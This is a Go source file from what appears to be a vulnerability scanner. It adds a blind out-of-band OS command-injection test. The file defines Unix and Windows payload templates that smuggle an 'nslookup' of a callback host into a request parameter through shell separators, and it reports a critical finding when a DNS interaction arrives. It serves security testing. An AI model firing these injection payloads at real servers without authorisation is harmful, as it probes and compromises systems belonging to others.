package cmdinjection

import (
	"context"
	"fmt"

	"bbtool/internal/oob"
)

// oobPayloadTemplates are PortSwigger's own documented "Blind OS
// command injection with out-of-band interaction" shape, across every
// Unix shell separator syntax markerEchoPayloads already covers -- %s
// is replaced with the real callback host each attempt. nslookup is
// used (not curl): it ships by default on virtually every Linux
// distribution and on Windows, unlike curl, which only ships built-in
// on Windows 10 1803+ and isn't guaranteed on a minimal/container Linux
// image -- the same reasoning PortSwigger's own lab uses this exact
// command for.
var oobPayloadTemplates = []string{
	"; nslookup %s ;",
	"| nslookup %s",
	"`nslookup %s`",
	"$(nslookup %s)",
	"&& nslookup %s",
	"|| nslookup %s",
	"\n nslookup %s",
}

// windowsOOBPayloadTemplates mirrors windowsMarkerEchoPayloads' own
// cmd.exe separator syntaxes.
var windowsOOBPayloadTemplates = []string{
	"& nslookup %s &",
	"| nslookup %s &",
}

// testBlindOOB attempts the out-of-band command-injection confirmation
// technique above -- the one technique this package's own doc comment
// used to document as a real, undone gap ("needs a real
// interactsh-protocol client... this project doesn't have built"). That
// client already exists (internal/oob's provider-agnostic Confirmer,
// already wired into ssrf/log4shell/wpxmlrpc/xxe); this retrofits it
// here the same way. Only ever attempted when confirmer is non-nil --
// no OOB provider configured means zero behavior change. get's own
// closure (built in Test/TestWithFetcher) already fires onAttempt per
// call, exactly like every other technique in this package -- no
// separate onAttempt plumbing needed here.
//
// A single failed attempt (timeout, a WAF block, a malformed request)
// must never abort the remaining payload templates -- each is an
// independent, standalone guess, not a sequence that depends on the
// last one succeeding -- so get's own error is deliberately ignored
// here rather than aborting send early; only a context-cancellation
// stops the loop. A negative OOB result (no interaction observed) is
// not reported at all, for the same reason ssrf.testBlindOOB/
// xxe.testBlindOOB's own doc comments give: a real negative OOB check
// is stronger evidence of "not vulnerable" than silence, never just a
// weaker positive.
func testBlindOOB(ctx context.Context, name, pageURL string, get fetchFunc, confirmer oob.Confirmer) *Finding {
	if confirmer == nil {
		return nil
	}
	var usedPayload, rawReq string
	confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
		tryTemplates := func(templates []string) error {
			for _, tmpl := range templates {
				if ctx.Err() != nil {
					return ctx.Err()
				}
				payload := "test" + fmt.Sprintf(tmpl, host)
				usedPayload = payload
				if _, _, rr, getErr := get(payload); getErr == nil && rr != "" {
					rawReq = rr
				}
			}
			return nil
		}
		if err := tryTemplates(oobPayloadTemplates); err != nil {
			return err
		}
		return tryTemplates(windowsOOBPayloadTemplates)
	})
	if err != nil || !confirmed {
		return nil
	}
	return &Finding{
		Title:    "Blind OS command injection confirmed in parameter " + name + " via real OOB callback",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Setting parameter %q to a value containing a shell command-separator sequence followed by a DNS "+
			"lookup of an external, attacker-controlled host caused the server to make a real outbound request to it -- confirmed "+
			"via an actual observed interaction, not a timing guess or reflected content. This proves the server passes this "+
			"parameter into a shell command unsanitized, even though the command's output is never visible in any response (a "+
			"genuinely blind/asynchronous command injection).\n\nReal OOB interaction: %s", name, detail),
		Evidence: fmt.Sprintf("%s=%s -> real OOB interaction: %s", name, usedPayload, detail),
		URL:      pageURL, RawRequest: rawReq,
	}
}
